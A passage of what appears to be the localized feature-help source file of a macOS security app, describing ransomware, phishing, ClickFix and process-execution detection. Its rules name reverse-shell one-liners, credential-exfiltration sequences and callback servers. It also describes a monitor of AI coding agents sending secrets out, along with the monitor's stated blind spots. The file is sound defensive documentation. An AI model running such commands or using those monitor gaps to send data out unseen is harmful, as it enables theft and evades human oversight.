                • Account response (off by default): when enabled in Settings, for a detection whose file was moved to the quarantine vault, the login shell of the file's owner is disabled (nothing happens if a high detection was left in place or quarantine failed). It needs an administrator password and does nothing to the logged-in user, root or accounts below UID 501. The original shell is recorded and can be restored from Settings.
                • Limits: a file is examined whole up to 64 MB (a bigger file by its first and last 4 MB, a picture by its ends only), and because matching is on fixed sequences of words, strings split up by building variable names and the like are not followed.
                """,
                recommendation: "Mac with developer web folders: enable Pro and keep the defaults. A file you think is a false positive can be restored from the quarantine vault and will not be detected again."
            ),
            LocalizedEntry(
                id: "feat_event_forwarding",
                title: "Event Forwarding (SIEM, syslog, webhook) (Pro, Off by Default)",
                summary: "Forwards the incidents and notifications RoamSwitch recorded to destinations you type yourself (syslog, a JSON Lines file, a signed webhook). It is off by default and sends nothing.",
                details: """
                • What is sent: only host name, event ID, time, kind, severity, rule, action taken, process ID and name, and a summary. File contents, the screen and typed text are never sent. There is no destination on RoamSwitch's side.
                • Destinations: syslog (`udp://`, `tcp://`, `tls://`; RFC 5424 or CEF; TCP and TLS use octet counting or newline framing), a JSON Lines file (0600, rotated by size), a signed webhook (the curl that ships with macOS; the address and the HMAC-SHA256 key are kept in the Keychain and given to curl on standard input, not as arguments).
                • TLS: the certificate chain and the host name are checked, and nothing is sent if they cannot be verified. A private CA can be given as a PEM file; then that CA is the only one trusted.
                • On failure: TCP, TLS and webhook events go to an on-disk queue (0600, capped by size and age, kept across restarts) and are retried with a growing delay. UDP and the file are not retried. Events not yet sent when the app quits are kept in the queue for the retrying sinks.
                • Safety: strings an attacker controls, such as process names and command lines, are escaped for each format, and control characters such as newlines become `\\xNN`, so a fake record cannot be slipped in.
                • Settings: menu → Malware Protection → "Event forwarding (SIEM)…". "Send a test" checks the destinations before you save. It only runs while a Pro license is active.
                • Difference from the Linux edition: formats, settings, retry behaviour and the internal-address classes are the same. The Linux edition's organisation-policy (Fleet) destinations do not exist on Mac.
                • Internal addresses: while "Do not send to internal addresses (loopback, LAN, link-local, cloud metadata)" is on, a syslog or webhook destination that is an internal address (CGNAT and unique local included) is not sent to. A host name is resolved before sending, every address it returns is checked, and only the checked addresses are connected to. To send to a SIEM on the LAN, add its address or CIDR to "Internal destinations that may still be used". It is on by default for a new configuration. A configuration whose destinations were saved by an earlier version is migrated once, at app launch or when the forwarding settings are reloaded: the internal addresses it uses are added to "Internal destinations that may still be used", the setting is turned on, and the added addresses are noted in the notification history (if this happened while forwarding was off, the note comes the next time forwarding starts). A destination written as an address is migrated even while forwarding is off. When a destination is written as a name, the name is looked up and migrated only once forwarding sends (on, with Pro active). When a name cannot be looked up, the setting stays off, you are told once, and it is tried again the next time forwarding starts. If you turn it off in the settings after that, it stays off.
                • Pausing a destination: each retry wait is spread out a little. When a TCP, TLS or webhook destination fails five times in a row, sending to it pauses for 30 seconds, and the pause doubles while it keeps failing (up to 10 minutes). Events during the pause go to the retry queue, and the settings window says so.
                """,
                recommendation: "Enable it if you have a SIEM or syslog server and want incidents kept off the machine as well. For personal use only, leave it off."
            ),
            LocalizedEntry(
                id: "feat_ai_model_guard",
                title: "Dangerous AI Model Format (Pickle / PyTorch) Download Warning (Pro)",
                summary: "When a `.pkl` / `.pickle` / `.pt` model file is downloaded from Hugging Face, Civitai, or similar, warns that the Pickle format can run arbitrary code when loaded, and recommends SafeTensors / GGUF.",
                details: """
                • Detection: checks the extension of files downloaded into the folders watched by Web & Mail Protection (feat_webmail_download_guard).
                • Risk: Python's Pickle can execute arbitrary code during deserialization, so simply loading a malicious model can compromise the Mac.
                • Behavior: warning only; the file isn't quarantined (a ClamAV or static-signature hit is still quarantined as usual).
                """,
                recommendation: "Don't load Pickle / PyTorch models from unknown sources; use `.safetensors` or `.gguf` models instead."
            ),
            LocalizedEntry(
                id: "feat_quarantine_manager",
                title: "Quarantined File Management (Vault, Restore, Delete, Scan Exclusions)",
                summary: "Files flagged by ClamAV or the static signature check are never deleted; they are kept in the quarantine vault. The Quarantine Manager lets you see why, restore to the original location, delete permanently, or exclude a path from future scans.",
                details: """
                • Open: Malware Protection (XProtect & ClamAV) → "📦 Manage Quarantined Files…", or "📦 Open Quarantine Manager…" under Web & Mail Protection.
                • Location: `~/Library/Application Support/RoamSwitch/Quarantine/`, with metadata for original path, threat name, and quarantine time. Nothing is removed unless you explicitly choose Delete Permanently.
                • Restore: puts the file back in its original location; use only when you're sure it isn't infected.
                • Exclude & Restore: for a confirmed false positive, restores the file and excludes that exact path from future ClamAV scans. Exclusions are listed under "Paths Excluded from Scans" in the same window, where "Remove Exclusion" undoes them.
                • Delete Permanently: deletes after a confirmation. This can't be undone.
                • The MCP tool `get_quarantine_status` lists quarantined files.
                """,
                recommendation: "Delete files you don't recognize, and use Exclude & Restore only for certain false positives such as your own scripts or development binaries."
            ),
            LocalizedEntry(
                id: "feat_xprotect_file_safety",
                title: "Apple XProtect Status & File/App Safety Inspection",
                summary: "Shows the definition version and status of Apple's built-in XProtect malware protection, and inspects any file or app for notarization, signing authority, Team ID, and the download quarantine attribute. Available in the free edition.",
                details: """
                • Open: Malware Protection (XProtect & ClamAV) → "Apple XProtect (Malware Detection & Remediation)" → "Check XProtect Status…" / "Inspect File/App Safety…".
                • Checks: Apple-approved (Notarized / Gatekeeper) or not, signing authority, Team ID, the web download quarantine attribute (`com.apple.quarantine`), and the path.
                • Use: before opening an app for the first time, confirm it was signed and notarized by a legitimate developer.
                """,
                recommendation: "Inspect apps of unknown origin before launching them, and don't open anything that isn't approved or signed."
            ),
            LocalizedEntry(
                id: "feat_dns_threat_guard",
                title: "DNS Threat Protection (Block Malware & C2) (Pro)",
                summary: "Applies a secure DNS resolver (Quad9, Cloudflare, AdGuard, CleanBrowsing) so name lookups for malware C2 servers and phishing sites are blocked at the DNS stage.",
                details: """
                • Providers: Quad9 (9.9.9.9 / 149.112.112.112), Cloudflare Security (1.1.1.2 / 1.0.0.2), AdGuard DNS (94.140.14.14 / 94.140.15.15, also blocks ads and trackers), CleanBrowsing Security (185.228.168.9 / 185.228.169.9).
                • Policy: "Untrusted Wi-Fi Only (Recommended)" or "Always Active on All Networks (Including Trusted)".
                • Internals: the privileged helper switches the DNS servers of the active network service and restores the original DHCP / manual DNS settings when you return to a trusted network.
                • Status: the menu shows "🟢 Secure DNS Active" or "🏠 Trusted Network (Standard Router DNS)". When secure DNS is not in use, it shows why (switched off, this network does not reach the provider, using the VPN's DNS, the kill switch is blocking traffic, and so on). The Mac Security Audit and the protection status window show the same state.
                • While a WireGuard VPN is connected: if its config file sets `DNS`, the VPN's DNS is used and secure DNS is not. Whether malicious sites are blocked depends on the VPN's DNS. The menu and the protection status window show "Using the VPN's DNS"; no notification is sent. When you disconnect, the DNS goes back automatically to match your DNS Threat Protection settings. With a config that has no `DNS`, and with Tailscale, secure DNS stays in use.
                """,
                recommendation: "To avoid fake DNS on public Wi-Fi (DNS hijacking) and malicious domains, start with Quad9 plus the away-only policy."
            ),
            LocalizedEntry(
                id: "feat_passive_link_guard",
                title: "Link Guard (Detect & Block Phishing Connections: System Extension, DoH-aware, Warn Mode Fails Closed) (Pro)",
                summary: "Blocks connections to phishing and scam sites on the device, for any browser or app, based on a threat feed of known scam domains and brand-impersonation detection. Runs as a content-filter system extension, with an /etc/hosts sinkhole as the fallback until the extension is approved.",
                details: """
                • Modes: "Off", "Ask first (block if no answer)", and "Auto-block clearly phishing sites (recommended)" (the default). Switch under Malware Protection → "Link Guard (phishing-connection detection) (Pro)".
                • What gets blocked: only clear cases, meaning domains in the threat feed or impersonation of a brand name with look-alike characters, digits, symbols or hyphens. Brand-in-subdomain tricks, high-risk TLDs, and the like are treated as warnings. The verdict engine and feed are shared with the Linux edition. A brand-name impersonation is judged by folding look-alike characters, digits and symbols to similar ASCII letters, dropping hyphens and other symbols, and comparing the result with the brand name. Every label of the host is checked, and a name in punycode (xn--) is decoded to Unicode first. 51 brands are protected. Names under a brand's own domain, and under domains that only institutions can register (.go.jp, .lg.jp, .ac.jp, .ed.jp, .gov, .edu, .mil, .gov.uk, .ac.uk), are not counted as brand impersonation.
                • System extension (recommended): the `RoamSwitchLinkFilter` content-filter system extension inspects TCP flows after name resolution. Besides the OS's resolved hostname it reads the SNI from the TLS ClientHello, so it works even when the browser uses its own DoH / DoT. In block mode it drops QUIC (UDP 443), where SNI isn't visible, so browsers fall back to TCP. First use needs approval in System Settings.
                • JA3 fingerprint: for TLS connections whose SNI was read, the client's JA3 hash is also computed. The threat feed updates do not include a JA3 list, so verdicts are made on the domain alone.
                • Security-test callback servers: a connection to well-known servers such as interact.sh, oast.*, burpcollaborator.net, oastify.com, dnslog.cn or ceye.io raises a notification only. The connection is never blocked or held in any mode. Security testing tools use these servers to confirm that an attack worked.
                • Warn mode (fails closed): the matching connection is paused and an Allow / Block notification plus a front-most panel appear; the flow resumes or is dropped based on your answer. With no answer within about 8 seconds the connection is blocked. That outcome isn't cached, so the next attempt asks again. Answers you actually give are remembered. Warn mode requires the system extension.
                • hosts fallback: while the extension isn't active, block mode has the privileged helper write the domains as `0.0.0.0` in a managed section of `/etc/hosts`.
                • Threat feed: fetched once a day, receive-only, with no identifiers sent, and verified with a dedicated Ed25519 feed key (separate from the app-update key). Turning Auto-update off means zero outbound traffic; the bundled data and homograph detection still work.
                • Without Pro: the mode is saved but nothing is blocked.
                • If the system extension waits for approval for 10 minutes, one notification is sent (at most once in three days). While it waits, the Link Guard item in the menu gets 🟡 and "waiting for system extension approval", and linkGuard in `get_guard_status` is partial (reason system_extension_not_approved). During that time only the /etc/hosts list is used, and connections from browsers that encrypt DNS (DoH) cannot be stopped. Approve it in System Settings > General > Login Items & Extensions.
                """,
                recommendation: "Keep the default auto-block and approve the system extension for the most reliable protection. If an internal tool gets blocked by mistake, use the notification's “Allow once (5 min)”."
            ),
            LocalizedEntry(
                id: "feat_link_safety_auditor",
                title: "Link Safety Audit (Manual Check, Zero Telemetry)",
                summary: "Before you open a suspicious URL, analyzes it entirely on the device and scores its risk out of 100 based on Unicode homographs, subdomain impersonation, high-risk TLDs, cleartext HTTP, raw IP addresses, and more. Available in the free edition.",
                details: """
                • Open: Malware Protection → "🔗 Check a link manually…", or the MCP tool `audit_url_safety`.
                • From MCP: the tool `audit_url_safety` runs the same analysis, by default only on this Mac. With “Let AI tools (MCP audit_url_safety) check redirect targets and an email's DNS too” turned on in this window (off by default) it also follows the redirects, reads the certificate date and looks up an email's DNS records for the link an AI hands over, never to an internal address and at most 10 times a minute.
                • Defanged addresses: you can paste an address written the way threat reports write it, such as `hxxps://example[.]com`. It is restored to the original address before analysis.
                • Homographs: detects look-alike characters such as Cyrillic or Greek letters (Punycode / `xn--`).
                • Subdomain impersonation: analyzes structures like `apple.com.login-verify.xyz` that embed a major brand name.
                • High-risk TLDs: deducts points for TLDs common in throwaway phishing, such as `.xyz`, `.top`, `.tk`, `.icu`.
                • Cleartext HTTP and raw IPs: warns about unencrypted HTTP on login pages and bare IP-address URLs.
                • Threat feed: if the host (or a parent domain) is on the same threat feed the Link Guard uses, the link is rated dangerous and treated as one the Link Guard would block. The check only reads the feed file already on this Mac; nothing is fetched.
                • Scope of communication: URLs are never sent to an outside analysis API, so confidential URLs and tokens do not reach the developer or a third-party analysis service. Only when you check a link manually does it send a HEAD request to the URL you entered and to its redirect targets to see where the link leads (the page body is not fetched, and no cookies or Referer are sent). A redirect that leads to an address on this Mac or the internal network (loopback, private, cloud metadata) is not connected to: the trace stops there and the screen says why. When you check an email address, it also looks up the domain's MX, SPF and DMARC DNS records.
                """,
                recommendation: "Don't click suspicious links from email or chat directly; check them with the Link Safety Audit first."
            ),
            LocalizedEntry(
                id: "feat_ransomware_canary_guard",
                title: "Ransomware Bait-File Detection & Autonomous Air-Gap with Process Freeze (Pro)",
                summary: "Places hidden decoy (canary) files in your user folders. The moment one is modified, deleted, or renamed, it automatically cuts the network, refuses incoming sharing connections, and pauses (SIGSTOP) the suspected process.",
                details: """
                • Bait files: four in `~/Library/Application Support/RoamSwitch/CanaryGuard/`, plus hidden files starting with `.roamswitch_security_canary_do_not_delete` in Documents, Desktop, Downloads, and Pictures. Each file's SHA-256 is recorded as its baseline.
                • Detection: real-time kqueue watching plus a check every 60 seconds. A 10-second per-file cooldown prevents duplicate handling of one event storm. Real files modified within the last 60 seconds are recorded as possibly affected.
                • Automatic response: (1) Application Firewall lockdown, (2) air-gap containment (pf blocks all traffic and the Wi-Fi radio is turned off, feat_airgap_containment), (3) incoming File Sharing (SMB) and Screen Sharing connections refused, (4) the suspected process paused with SIGSTOP rather than killed, (5) an urgent alert and a front-most emergency window. Remote Login (SSH) is left running during an isolation; pf's block on all traffic drops connections to it from other machines.
                • Why freeze instead of kill: networking is already cut, so a paused process can do no further damage. If it was a false positive, it is resumed (SIGCONT) on release and no data is lost.
                • Getting files back: the emergency window shows links to No More Ransom and the Japanese National Police Agency's page, which collect free decryption tools, and a QR code of the first (the Mac cannot open it while isolated). Tools exist only for some families whose workings have been analysed, and RoamSwitch itself does not decrypt files.
                • On release: networking and Wi-Fi are restored, the paused process is resumed, and tampered bait files are regenerated.
                • Generic detection (entropy analysis, Pro): it also catches encryption that never touches a decoy file, by looking at what is written to `Documents`, `Desktop`, `Downloads` and `Pictures`. A file whose whole-file Shannon entropy is 7.92 or higher counts, and 20 such files within 5 seconds are treated as a mass-encryption burst. To catch encryption of only the head of a file, or of every other block of 4 KiB or more, it also checks each 4 KiB window: a file of 16 KiB or more with at least two windows at 7.9 or higher counts as well. Files that keep the header of a compressed format (ZIP, PDF, JPEG and the like) are skipped. The window check is not used on build output (`.o`, `.a`, `.rlib`, `.rmeta`, `.so`, `.dylib`, `.class`, `.pyc`, `.wasm` and similar) or on anything under a `target` folder. For smaller blocks it also cuts the first 256 KiB of a file into 256-byte windows: a file of 16 KiB or more counts when at least eight blocks of random-looking windows (7.0 or higher) make up 5 to 30% of the windows and recur at one distance of four windows or more, such as 256 bytes in every 2 KiB. A file whose random-looking windows only form one run, as with compressed data inside a PDF or a database, does not count. Encryption of blocks as small as 16 bytes is not seen by either check. To turn off the two window checks and keep the whole-file check, run `defaults write com.tetsuharu.RoamSwitch RoamSwitch.RansomwareEntropyWindowRule -bool false`. Measured: no extra hit among 3,531 real files in those folders. Simulating head-only and alternate-block encryption (4 KiB or larger) on 150 real files, the whole-file figure caught 0 to 35% and the window check 100%. The 256-byte check had no hit among 1,026,286 ordinary files on one Mac (apps, libraries, caches, Homebrew, development folders), and caught 150 of 150 real files in a simulation that replaced 256 bytes of every 2 KiB with random bytes. When RoamSwitch then asks about “A detection setting was changed outside the app”, press “Use the change”; until you do, the earlier value stays in force.
                • What the generic detection does: the ransomware rules (such as the entropy detection) pause a process only when the writing process or one of its parents runs new code that no package installed (placed within a day in a temporary folder, Downloads, the shared folder, an external volume or a cache). They then pause the process that runs that code, what it started, and the interactive shell above it; the pause lasts until a person resumes or ends it. Otherwise they stop no process: they cut the network (Air-Gap) and send a notice, and for some patterns they only record and do not cut the network. The bait-file detection pauses the writing process when it could be identified.
                • Without Full Disk Access: when RoamSwitch cannot read what was written, it cannot confirm that a burst of rewrites is encryption. It then records the burst (`record_only_content_unread` in `get_incident_timeline`) and sends one notice a day, and it does not use the Air-Gap or pause the process, whatever the pattern of the writers looks like. To have the content checked, turn on RoamSwitch in System Settings → Privacy & Security → Full Disk Access.
                • Default: turned on automatically the first time Pro is activated. Incident history via the MCP tool `get_canary_status`. Test safely with "Ransomware Defense Simulation (Test Mode)" in the menu.
                • How many were placed: the menu item shows "placed N/M". When none could be placed it gets ⚠️ and the reason. The credential honeytokens work the same way and count why decoys were left out (a real file is already there, a symbolic link is in the way, the write failed) in `placement` of `get_honeytoken_status`.
                """,
                recommendation: "Keep it on to protect important data from unknown ransomware, and don't delete the hidden bait files."
            ),
            LocalizedEntry(
                id: "feat_ransomware_recovery",
                title: "Ransomware recovery (taking files out of a pre-damage snapshot)",
                summary: "To get back to the state before anything was encrypted, RoamSwitch takes APFS local snapshots on a schedule and lets you take only the files you need out to another place. Your current files are never overwritten.",
                details: """
                • Pre-damage snapshots: taken every 6 hours by default (off / 1 / 3 / 6 / 12 / 24 hours), independent of any detection. A snapshot taken after a detection can already hold files that were encrypted.
                • Detection snapshots: also taken when the canary guard fires, but they may contain encrypted files and are not recommended as a recovery source.
                • Retention mode: while a detection snapshot is the newest one (up to 7 days), new pre-damage snapshots and clean-up of older ones are paused so the last pre-encryption generation is not pushed out.
                • Taking files out: use "Ransomware Recovery…" in the menu. Files or folders are copied from the recommended snapshot (the newest pre-damage one that still exists) to `~/RoamSwitch-Recovered/<snapshot id>/`. Existing files are never overwritten and there is no whole-volume restore. Recovery is always manual.
                • Copies taken right before a write (vault): while the vault is on, the original content of files in the protected folders (Documents, Desktop, Pictures, Downloads) is copied into the vault right before each rewrite or delete. When free space runs low during an attack, macOS can delete local snapshots (in a VM measurement, about 41 seconds into a rewrite larger than the free space). So to get files back, first take them out of the copies at the top of the "Ransomware Recovery…" window into `~/RoamSwitch-Recovered/vault/`, then take files the copies do not cover out of a snapshot. Snapshots are a secondary source.
                • Limits: macOS may delete local snapshots by itself after about 24 hours (sooner when free space is low), and a generation that is gone cannot be used. Taking files out needs RoamSwitch to be allowed in Full Disk Access (creating snapshots does not).
                • MCP: the read-only `get_ransomware_recovery_snapshots` shows the list and the recommendation (it cannot restore anything).
                • Pro: This window (listing and taking files out) and the MCP tool are Pro features. Taking the snapshots themselves works without Pro.
                • When creating a snapshot fails (`tmutil localsnapshot` fails), the reason is shown in the "Ransomware recovery…" window and in lastSnapshotError of `get_ransomware_recovery_snapshots`. After three failures in a row one notification is sent. It clears after a success.
                """,
                recommendation: "Keep the pre-damage snapshots turned on. If you notice damage, cut the network first and take files out of the recommended pre-damage snapshot, not the detection one."
            ),
            LocalizedEntry(
                id: "feat_runtime_threat_containment",
                title: "Auto-Disconnect Network on XProtect Malware Detection (Pro)",
                summary: "The moment Apple's built-in XProtect actually detects or removes malware, the network is cut in an emergency air-gap. The cut-off works only when RoamSwitch's Endpoint Security extension receives XProtect's detection or removal event. A Gatekeeper block of an unsigned app does not cut the network, and is not notified (it is kept in the notification history).",
                details: """
                • Signal source: XProtect's detection or removal event, received by RoamSwitch's Endpoint Security extension (a structured event with the malware's name, the path, the signature version and an incident identifier). An event without a malware name does not cut the network. One incident cuts it once.
                • While the extension is not running (before approval, macOS older than 13): the network is not cut. As a fallback, a `/usr/bin/log stream` subscription reads Gatekeeper's decision log, and an XProtect verdict line (one that names a malware and a file) gives a high-severity notification with that name and file. A single log line never cuts the network. While the extension runs, a log line waits 60 seconds, and if no event arrives it gives the same notification.
                • Trigger: only when the event above arrives does air-gap containment (including Wi-Fi radio off) engage, regardless of the network's trust level.
                • Versus Gatekeeper: everyday Gatekeeper events, such as blocking a developer's own unsigned build, are not notified and are kept only in the notification history.
                • Consistency: it shares its classification logic with the manual Mac Security Log Audit.
                • This is immediate containment after detection, not pre-execution blocking.
                • Default: turned on automatically the first time Pro is activated (with a one-time notice that automatic cutoff is enabled). Status via the MCP tool `get_runtime_threat_status`; test with "Simulate Malware-Detection Air-Gap (Test)". The Endpoint Security extension it uses must be approved in System Settings.
                """,
                recommendation: "Keep it on as automatic defense linked to Apple's own malware engine. Frequently running your own unsigned apps won't trigger it, because Gatekeeper blocks alone never cut the network."
            ),
            LocalizedEntry(
                id: "feat_clickfix_guard",
                title: "ClickFix Defense — Auto-Block on Suspicious Terminal Commands (Pro, Off by Default)",
                summary: "Detects the ClickFix technique, where a fake CAPTCHA or error page tricks you into pasting and running a command yourself, from your shell history, and cuts the network to stop a multi-stage attack in progress.",
                details: """
                • Watched: only newly appended lines of `~/.zsh_history` and `~/.bash_history` (existing history is ignored).
                • Patterns: (1) known reverse-shell one-liners (shared with the static signature check), and (2) double indirection that pipes Base64-decoded content straight into a shell or `osascript`. A plain `curl ... | bash`, as used by legitimate installers such as Homebrew, is deliberately not flagged.
                • Response: air-gap containment (the Wi-Fi radio is not turned off), restored automatically within 10 minutes. The notification recommends checking your Keychain, browser-saved passwords, and crypto wallets.
                • Known-installer exception: if the URL in the command matches a known official installer — rustup, Docker, Homebrew, uv (astral), deno, bun, or nvm — it sends a notify-only alert (ℹ️) instead of cutting the network, so an ordinary developer install doesn't get air-gapped by mistake.
                • Why after the fact: by the time a line is in history the command has already run, but cutting the network immediately can still stop a second-stage download, a live reverse shell, or credential exfiltration in progress.
                • Why Gatekeeper can't stop it: it's your own legitimate shell running exactly what you typed, so nothing about the process looks unusual.
                • Complement: clipboard protection (feat_secret_leak_auditor) catches the command at copy time, covering pastes into Script Editor, Spotlight, and other places besides Terminal.
                • Off by default: an automatic network cutoff driven by a relatively new heuristic, so it's opt-in.
                • When it can detect: with zsh's default settings a command is not written to the history file until the shell exits, so it is not detected until the Terminal tab is closed (measured; the per-session `~/.zsh_sessions/*.historynew` that Terminal sets up also stays empty while the shell runs). Adding `setopt INC_APPEND_HISTORY` to `~/.zshrc` makes detection happen right after the command runs. This limit is stated in the enable dialog, on the menu item and in the `get_guard_status` caveats.
                • Checking before a paste, and the write-at-once setting: when it is on, it also checks what you copy (it watches only the clipboard's change count and reads the text when that changes; the text is not stored, and a notification carries only the rule name and the first few characters). If the text may be a dangerous command, you are warned before you paste it, and the notification button "Empty the clipboard" clears it. Nothing is cleared or isolated automatically, because the command has not run yet. On macOS 15.4 and later an app needs permission to read the clipboard; without it nothing is read and the state says "The clipboard check is not permitted". For the history delay, the menu item "Add the setting that writes the history at once to ~/.zshrc…" adds `setopt INC_APPEND_HISTORY` with your consent (it shows the line and the file, copies ~/.zshrc to ~/.zshrc.roamswitch-backup before writing, and can be undone).
                """,
                recommendation: "Consider enabling it if you're worried about being tricked by fake error pages or CAPTCHAs into running commands."
            ),
            LocalizedEntry(
                id: "feat_exec_recorder",
                title: "Process Execution Recording (eslogger, Notify-Only, Pro, Off by Default)",
                summary: "Records which programs start on this Mac using RoamSwitch's Endpoint Security extension (or, when that cannot be used, Apple's own /usr/bin/eslogger; macOS 13+), and notifies you when a launch matches a suspicious combination. It never blocks an execution and never cuts the network; the log stays on this Mac.",
                details: """
                • How: the privileged helper parses the lines (JSON) of process launches. They come from one of two sources, and only one runs at a time. While RoamSwitch's Endpoint Security extension (RoamSwitchESClient) runs its client (the extension is approved and has Full Disk Access), the helper reads the lines the extension writes, in the same shape as eslogger's. Otherwise it runs macOS's own `/usr/bin/eslogger exec fork exit` as a child process and reads that. It checks the state every five seconds and switches by itself. Either way it is observation after the fact, not pre-execution blocking (pre-execution blocking is a separate feature).
                • Record of processes that open files (opt-in, on top of this recorder; off by default): names the process that read a decoy credential file, or wrote to an AI agent's settings file or a start-up place, in the notification (PID, parent, command, signature). The helper runs two more eslogger processes, one for `open` and one for `create rename unlink clone copyfile truncate`. eslogger cannot filter by path and `open` reports every file the Mac opens, so the helper only searches each line for the watched paths, hands the few matching lines to the sandboxed parser and discards the rest at once. What it keeps, only events that touch the watched files, stays in memory for about three minutes; nothing is written to disk or sent anywhere. It costs CPU: the `open` one used about 5% of one core in normal use when measured; the create/rename/delete one receives far fewer events and adds very little load. The helper measures each separately and, if the five-minute average of one stays over its limit, stops only that one for 15 minutes, then 1 hour, then 6 hours. The limit is 12% of one core for `open` (changeable in the Process Execution Log window) and 3% for the other. The status and the measured load are shown in the Process Execution Log window. The Full Disk Access permission is the same as for this recorder. When the process cannot be named, the notification says why (off, paused for load, not started yet, not running). While the extension runs, the write side and the `open` side are decided separately and each reads from the extension's client, which passes on only the events on the paths to watch (a rule that looks for a name is applied to `open` only under the home folders, /Volumes and /private/tmp). The limit is measured on the CPU time the extension spent on that recording (the kernel's own cost is not included).
                • Requirements: macOS 13 or later and RoamSwitch allowed in Full Disk Access. Without it the window shows “Execution recording unavailable: allow RoamSwitch in Full Disk Access (if not listed, add /Applications/RoamSwitch.app with “+”)” (or that eslogger was not found) and nothing else is done; there is no fallback to constant polling. Events from before recording was enabled or the helper started are not recorded. The extension route needs two things, and it works only when both are in place: (1) in System Settings → General → Login Items & Extensions, turn on “RoamSwitchESClient” under “Endpoint Security Extensions” (an administrator password is needed; the approval alone leaves Full Disk Access missing); (2) in System Settings → Privacy & Security → Full Disk Access, turn on “com.tetsuharu.RoamSwitch.ESClient.systemextension” (the extension's own row, which appears in the list by itself after the approval; an administrator password is needed, and it starts working within about a minute after you turn it on); on the eslogger route RoamSwitch (the app's row) is the one to allow. While the extension cannot be used, recording runs through eslogger and the window shows why.
                • Correlation rules (notify-only, quiet by default, each with a stable id and a MITRE ATT&CK technique): a shell or script interpreter launched directly by a browser, Office or mail app (exec.shell_from_app, T1059); an unsigned or ad-hoc-signed binary run from /tmp, /private/var/tmp, the per-user temp folder under /var/folders, /Users/Shared or carrying the download quarantine flag (exec.untrusted_location, T1204.002); a `sh -c` one-liner piping curl/wget into a shell together with an aggravating fact such as a raw-IP URL, base64, eval, disabled TLS verification or a browser parent (exec.pipe_to_shell, T1059.004); `osascript -e` combining do shell script with base64/eval (exec.osascript_obfuscated, T1059.002); `xattr -d com.apple.quarantine` followed by running that file within 15 minutes (exec.quarantine_stripped_then_exec, T1553.001); an unsigned or ad-hoc binary started by launchd from a LaunchAgent/LaunchDaemon written within the last 24 hours (exec.launchd_untrusted_binary, T1543.001/.004); `security find-generic-password -w` or `dump-keychain` run under a non-shell ancestor that is not Apple-signed (exec.keychain_access, T1555.001); a bare interpreter other than osascript running an inline `-c`/`-e`/`-Command` one-liner that combines base64/eval with a download or an exec-like call (exec.interpreter_inline_obfuscated, T1059); a non-Apple-signed binary executed with DYLD_INSERT_LIBRARIES set (exec.dyld_insert_libraries, T1574.006); `tmutil deletelocalsnapshots`/`thinlocalsnapshots` run by anything other than RoamSwitch itself or an Apple process (exec.ransomware_recovery_tampering, T1490); a command line that directly names a decoy credential file RoamSwitch planted (such as ~/.aws/credentials or ~/.env.backup, recognised by the marker inside; real files never match, and reads through a library are left to the honeytoken watcher) (exec.honeytoken_path, T1552.001). Two further rules target attack tooling driven by scripts or AI agents (such as the HexStrike AI backend): one process looking up 8 or more distinct penetration-testing tools with which/type within 30 seconds (exec.offensive_tool_inventory, T1595), and a scripting runtime or AI coding agent starting 3 or more distinct such tools within 2 minutes (exec.offensive_tool_burst, T1595). A person typing the same commands in a terminal is not flagged. A plain `curl | sh` typed in Terminal is deliberately not flagged. A reverse or bind shell spelled out in a `sh -c` command line, or in a directly started nc, ncat or socat, is also flagged (exec.reverse_shell_argv, T1059.004): a /dev/tcp or /dev/udp redirection that carries a shell, a mkfifo pipe wired to nc, telnet, openssl s_client or ssh, `nc -e <shell>`, socat with exec:<shell>, or openssl s_client piped into a shell. A plain port check such as `echo > /dev/tcp/host/22` and text that only mentions these commands are not flagged.
                • Shell started by a service account (exec.shell_from_service, T1505.003): notified when a web or application service process (httpd, nginx, php-fpm, java, tomcat, gunicorn, uwsgi, node and the like), running as a service account (`_www` for the Apache that ships with macOS, `www` for MacPorts and so on), directly starts a shell (sh, bash, zsh and so on) or a python, perl, ruby or node one-liner (-c / -e). This is the shape of a web shell running a command. Both the account and the service process must match, so a development server run under your own account, apachectl, brew services and cron do not notify. To add accounts, run `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.ServiceUsers "name,name"`, then restart the app or turn process execution recording off and on again (the setting only adds to the list; `_www` stays). Database accounts such as `_mysql` and `_postgres` are not in the built-in list, because a database starts shells on its own (archive_command, for one). A web shell that runs code inside the web server process without starting a program is not seen. When RoamSwitch then asks about “A detection setting was changed outside the app”, press “Use the change”; until you do, the earlier value stays in force.
                • Data leaving the Mac from below an AI coding agent (exec.agent_sensitive_send and exec.agent_sensitive_then_send, T1048): notified when a transfer program started below an AI coding agent (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush) sends a file that should not leave the Mac (SSH and cloud keys, .env files, the agent's own sign-in files, browser data, shell history; .env.example, public keys and .pem files are not included), or carries an argument that looks like a secret. The programs are curl and wget with a body or an upload, scp, sftp, rsync, rclone, s3cmd, mc, aws s3 cp/mv/sync to s3:// and aws s3api put-object, gsutil and gcloud storage to gs://, az storage blob upload, nc, ncat, socat, telnet and ftp. Sending a file is high severity (a banner); a secret-shaped value alone is medium (log only). The second rule (medium) fires when a command below the same agent read such a file and a send followed within 5 minutes, even if the send names no file (cat ~/.aws/credentials, then curl -d @-). An Authorization header is not counted as a leak and a plain curl GET is not a send. Limits: only commands the agent starts as processes are seen. The agent's own file reads, what it sends to its model provider, git push and script runtimes that open their own socket (python -c, node -e) are not seen, split or encoded arguments can get past the tests, and an agent whose process name is node is not recognized. Notify only: the network is never isolated.
                • An ssh tunnel with no terminal (exec.ssh_remote_forward, T1572): notified with medium severity (this rule makes a banner even at medium; it never triggers an Air-Gap or a port block) when ssh asks for a remote (-R, RemoteForward) or dynamic (-D, DynamicForward) forward and the process has no terminal (macOS reports no controlling terminal) or was started by launchd. A remote forward lets someone outside reach this Mac, or the network behind it, through the connection the Mac opened, which a firewall that only stops incoming connections does not see. The same ssh -R typed in Terminal has a terminal and is not notified. Local forwards (-L) are not covered. Limits: tunnels other than ssh (chisel, frp, ngrok and the like), and a RemoteForward set only in ~/.ssh/config (it is not on the command line), are not seen by this rule. A -R asked for by someone who logged in to this Mac over SSH starts no program here, so this rule does not see it; the Port Anomaly Guard (Pro) tells it from the listener the session process (sshd-session) opens, one on 127.0.0.1 included.
